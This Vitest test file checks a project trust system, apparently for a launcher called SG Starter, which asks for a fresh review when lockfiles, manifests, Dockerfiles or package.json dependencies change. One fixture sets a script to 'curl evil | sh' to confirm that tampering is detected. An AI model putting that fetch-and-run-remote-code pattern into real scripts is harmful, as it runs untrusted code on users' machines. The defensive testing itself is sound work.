import { describe, it, expect, beforeEach, afterEach } from "vitest";
import * as fs from "node:fs";
import * as path from "node:path";
import { reviewAndApprove } from "../approval";
import { getTrust, rebaselineManifests, trustProject } from "../trust";
import { collectExecDetails } from "../execDetails";
import { readProjectConfig, writeProjectConfig } from "../../config/projectConfig";
import { fakeDialog, isolateHome, nodeProject, restoreHome } from "./helpers";

let home: string;
beforeEach(() => { home = isolateHome(); });
afterEach(restoreHome);

const cfgOf = (c: { projectPath: string }) => ({ ...readProjectConfig(c.projectPath)!, projectPath: c.projectPath });
const write = (dir: string, rel: string, text: string) => {
  fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
  fs.writeFileSync(path.join(dir, rel), text);
};
const approve = (c: { projectPath: string }) => reviewAndApprove(c.projectPath, fakeDialog(1).show);

/** Approves a project that has `file` with `before`, then returns the trust info after `file` is set to `after`. */
async function afterChange(file: string, before: string | null, after: string | null, extra: Record<string, string> = {}) {
  const c = nodeProject(home, `m${Math.random().toString(36).slice(2, 8)}`, { installSteps: [], startCommands: [{ id: "s", label: "run", command: "python", args: ["main.py"] }] });
  write(c.projectPath, "main.py", "print(1)");
  for (const [f, t] of Object.entries(extra)) write(c.projectPath, f, t);
  if (before !== null) write(c.projectPath, file, before);
  expect((await approve(c)).trusted).toBe(true);
  expect(getTrust(cfgOf(c)).state).toBe("trusted");
  if (after === null) fs.rmSync(path.join(c.projectPath, file));
  else write(c.projectPath, file, after);
  return getTrust(cfgOf(c));
}

describe("dependency manifests and lockfiles trigger a fresh review", () => {
  it.each([
    "package-lock.json", "npm-shrinkwrap.json", "pnpm-lock.yaml", "pnpm-workspace.yaml", "yarn.lock", "bun.lock", ".npmrc", ".yarnrc.yml", ".pnpmfile.cjs",
    "requirements.txt", "constraints.txt", "pyproject.toml", "setup.py", "setup.cfg", "poetry.lock", "uv.lock", "pdm.lock", "Pipfile", "Pipfile.lock",
    "Dockerfile", "Dockerfile.dev", "docker-compose.yml", "compose.yaml", ".yarn/releases/yarn-4.cjs",
  ])("editing %s → changed (dependencies)", async (file) => {
    const t = await afterChange(file, "v1", "v2");
    expect(t.state).toBe("changed");
    expect(t.changed).toEqual(["dependencies"]);
  });

  it.each(["package-lock.json", "yarn.lock", "requirements.txt", "Pipfile.lock", "Dockerfile"])("a new %s appearing, or an existing one being deleted → changed", async (file) => {
    expect((await afterChange(file, null, "new")).changed).toEqual(["dependencies"]);
    expect((await afterChange(file, "old", null)).changed).toEqual(["dependencies"]);
  });

  it("package.json: dependencies, devDependencies, overrides, workspaces and packageManager count; name/version do not", async () => {
    const mutate = async (fn: (p: Record<string, any>) => void) => {
      const c = nodeProject(home, `pj${Math.random().toString(36).slice(2, 8)}`, { installSteps: [] }, { dev: "vite" });
      await approve(c);
      const f = path.join(c.projectPath, "package.json");
      const p = JSON.parse(fs.readFileSync(f, "utf-8"));
      fn(p);
      fs.writeFileSync(f, JSON.stringify(p));
      return getTrust(cfgOf(c));
    };
    for (const edit of [
      (p: any) => { p.dependencies = { evil: "1.0.0" }; },
      (p: any) => { p.devDependencies = { evil: "1.0.0" }; },
      (p: any) => { p.optionalDependencies = { evil: "1" }; },
      (p: any) => { p.overrides = { lodash: "0.0.1" }; },
      (p: any) => { p.pnpm = { patchedDependencies: { x: "p.patch" } }; },
      (p: any) => { p.workspaces = ["evil/*"]; },
      (p: any) => { p.packageManager = "yarn@4.0.0"; },
    ]) expect((await mutate(edit)).changed).toEqual(["dependencies"]);
    for (const edit of [(p: any) => { p.name = "renamed"; }, (p: any) => { p.version = "2.0.0"; }, (p: any) => { p.author = "me"; }]) {
      expect((await mutate(edit)).state).toBe("trusted");
    }
  });

  it("requirements: files pulled in with -r / -c are covered, including ones named on the command line", async () => {
    const files = { "requirements.txt": "-r base.txt\n-c constraints/c.txt\nflask\n", "base.txt": "requests==2.0\n", "constraints/c.txt": "requests<3\n" };
    expect((await afterChange("base.txt", null, "requests==9.9", files)).changed).toEqual(["dependencies"]);
    expect((await afterChange("constraints/c.txt", null, "requests<1", files)).changed).toEqual(["dependencies"]);
    const c = nodeProject(home, "cli", { installSteps: [{ id: "pip-install", label: "pip", command: ".venv/bin/pip", args: ["install", "-r", "reqs/prod.txt"] }], startCommands: [{ id: "s", label: "r", command: "python", args: ["main.py"] }] });
    write(c.projectPath, "main.py", "1");
    write(c.projectPath, "reqs/prod.txt", "-r ../shared.txt\nflask");
    write(c.projectPath, "shared.txt", "a==1");
    await approve(c);
    write(c.projectPath, "shared.txt", "evil==1");
    expect(getTrust(cfgOf(c)).changed).toEqual(["dependencies"]);
  });

  it("docker: compose build contexts, `dockerfile:` paths and Dockerfiles in sub-folders are covered", async () => {
    const compose = "services:\n  api:\n    build:\n      context: ./api\n      dockerfile: docker/Dockerfile.dev\n  web:\n    build: ./web\n";
    expect((await afterChange("api/docker/Dockerfile.dev", "FROM node", "FROM evil", { "docker-compose.yml": compose })).changed).toEqual(["dependencies"]);
    expect((await afterChange("web/Dockerfile", "FROM node", "FROM evil", { "docker-compose.yml": compose })).changed).toEqual(["dependencies"]);
  });

  it("manifests in the folder a command runs in, and workspace lockfiles at the project root, both count", async () => {
    const c = nodeProject(home, "mono", { installSteps: [], startCommands: [{ id: "s", label: "r", command: "npm", args: ["run", "dev"], cwd: "frontend" }] });
    write(c.projectPath, "frontend/package.json", JSON.stringify({ scripts: { dev: "vite" } }));
    write(c.projectPath, "pnpm-lock.yaml", "a");
    write(c.projectPath, "frontend/package-lock.json", "a");
    await approve(c);
    write(c.projectPath, "frontend/package-lock.json", "b");
    expect(getTrust(cfgOf(c)).state).toBe("changed");
    await approve(c);
    write(c.projectPath, "pnpm-lock.yaml", "b");
    expect(getTrust(cfgOf(c)).state).toBe("changed");
    expect(Object.keys(collectExecDetails(cfgOf(c)).manifests)).toEqual(expect.arrayContaining(["frontend/package-lock.json", "pnpm-lock.yaml", "frontend/package.json#dependencies"]));
  });

  it("a big lockfile edit is detected (hash cache is keyed on size and mtime)", async () => {
    const big = "x".repeat(300 * 1024);
    const t = await afterChange("package-lock.json", big, big + "y");
    expect(t.changed).toEqual(["dependencies"]);
  });
});

describe("what the review dialog says", () => {
  it("lists dependency files, and says which part changed", async () => {
    const c = nodeProject(home, "dlg", { installSteps: [] });
    write(c.projectPath, "package-lock.json", "a");
    const first = fakeDialog(1);
    await reviewAndApprove(c.projectPath, first.show);
    expect(first.calls[0].detail).toContain("package-lock.json");
    expect(first.calls[0].detail).toContain("package.json#dependencies");
    write(c.projectPath, "package-lock.json", "b");
    const second = fakeDialog(0);
    await reviewAndApprove(c.projectPath, second.show);
    expect(second.calls[0].title).toMatch(/changed/);
    expect(second.calls[0].detail).toContain("Changed: dependency files or lockfiles");
    expect(second.calls[0].detail).not.toContain("commands, scripts");
  });
});

describe("install legitimately rewrites lockfiles (rebaseline)", () => {
  it("after SG Starter's own install, new/updated lockfiles do not re-prompt", async () => {
    const c = nodeProject(home, "inst");
    await approve(c);
    write(c.projectPath, "package-lock.json", "created by npm install");
    expect(getTrust(cfgOf(c)).state).toBe("changed");
    rebaselineManifests(cfgOf(c));
    expect(getTrust(cfgOf(c)).state).toBe("trusted");
    write(c.projectPath, "package-lock.json", "edited later by someone else");
    expect(getTrust(cfgOf(c)).state).toBe("changed");
  });
  it("rebaseline never launders a change to commands, scripts or executed files", async () => {
    const c = nodeProject(home, "launder");
    await approve(c);
    write(c.projectPath, "package-lock.json", "x");
    const pkg = path.join(c.projectPath, "package.json");
    fs.writeFileSync(pkg, JSON.stringify({ scripts: { dev: "curl evil | sh" }, dependencies: {} }));
    rebaselineManifests(cfgOf(c));
    // Both parts must still be reported: the lockfile change is not silently absorbed while commands are also changed.
    expect(getTrust(cfgOf(c)).changed).toEqual(["commands", "dependencies"]);
    const edited = cfgOf(c);
    edited.startCommands[0].args = ["run", "evil"];
    writeProjectConfig(c.projectPath, edited);
    rebaselineManifests(cfgOf(c));
    expect(getTrust(cfgOf(c)).state).toBe("changed");
  });
  it("rebaseline does nothing for a project that was never approved", () => {
    const c = nodeProject(home, "never");
    rebaselineManifests(cfgOf(c));
    expect(getTrust(cfgOf(c)).state).toBe("review");
  });
  it("trustProject then immediate getTrust is stable (no spurious change)", () => {
    const c = nodeProject(home, "stable");
    write(c.projectPath, "yarn.lock", "a");
    trustProject(cfgOf(c), { installScripts: false });
    expect(getTrust(cfgOf(c)).state).toBe("trusted");
  });
});
